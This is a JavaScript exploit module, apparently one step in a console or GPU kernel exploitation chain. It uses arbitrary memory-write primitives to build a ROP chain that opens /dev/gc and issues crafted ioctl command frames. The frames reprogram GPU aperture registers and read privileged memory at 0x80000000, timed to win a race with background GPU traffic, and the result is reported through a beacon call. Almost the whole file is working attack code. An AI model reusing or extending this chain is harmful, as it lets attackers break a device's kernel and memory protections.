// probe456 — single-chain aperture activation + TC read (minimize exposure).
// probe455 crashed between the HIGH write and the next round; the window is a
// race with background GPU traffic. Here the whole sequence runs in ONE ROP
// chain with five distinct frame buffers, so the window is live for only a few
// microseconds:
//   write mem 0x2000 -> 0x2985 (LOW)
//   write mem 0x2002 -> 0x2986 (HIGH [0x80000000,0x80080000))
//   TC/L2 read 0x80000000 -> 0x226e
//   READ
// Rounds: 0 open | 1 mega-chain | 2 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const MEM_LO = 0x00144000, MEM_HI = 0x000000f8;
const W_LO = 0x80000000, W_HI = 0x80080000;
let P = 0, C = 0, ro = 0, fd = -1;
let frames = [];
let val = 0;
function zero(f) { for (let i = 0; i < 72; i++) write8(f + i, 0); }
function writeframe(f, value) {
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000); write32(f + 0x38, 0xc0001000); write32(f + 0x3c, 0);
  write32(f + 0x04, 0xc0033700); write32(f + 0x08, 0x00000200);
  write32(f + 0x0c, MEM_LO); write32(f + 0x10, MEM_HI); write32(f + 0x14, value);
  write32(f + 0x18, 0xc0001000); write32(f + 0x1c, 0);
}
function copyMemReg(f, lo, hi, dst) {
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000); write32(f + 0x38, 0xc0011000);
  write32(f + 0x04, 0x80000000); write32(f + 0x08, 0xc0044000); write32(f + 0x0c, 0x00100002);
  write32(f + 0x10, lo); write32(f + 0x14, hi); write32(f + 0x18, dst); write32(f + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  for (let i = 0; i < 5; i++) frames.push(malloc(72));
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeframe(frames[0], W_LO >>> 18);
    copyMemReg(frames[1], MEM_LO, MEM_HI, 0x2985);
    writeframe(frames[2], W_HI >>> 18);
    copyMemReg(frames[3], MEM_LO, MEM_HI, 0x2986);
    copyMemReg(frames[4], W_LO, 0, 0x226e);
    const c = [];
    for (let i = 0; i < 5; i++) {
      c.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, frames[i]], tag: 'f' + i });
      c.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'r' + i });
      c.push({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'c' + i });
    }
    c.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'res' });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 2) { val = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P456', `val=0x${val.toString(16)}|real=${val !== 0x0ff00000 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
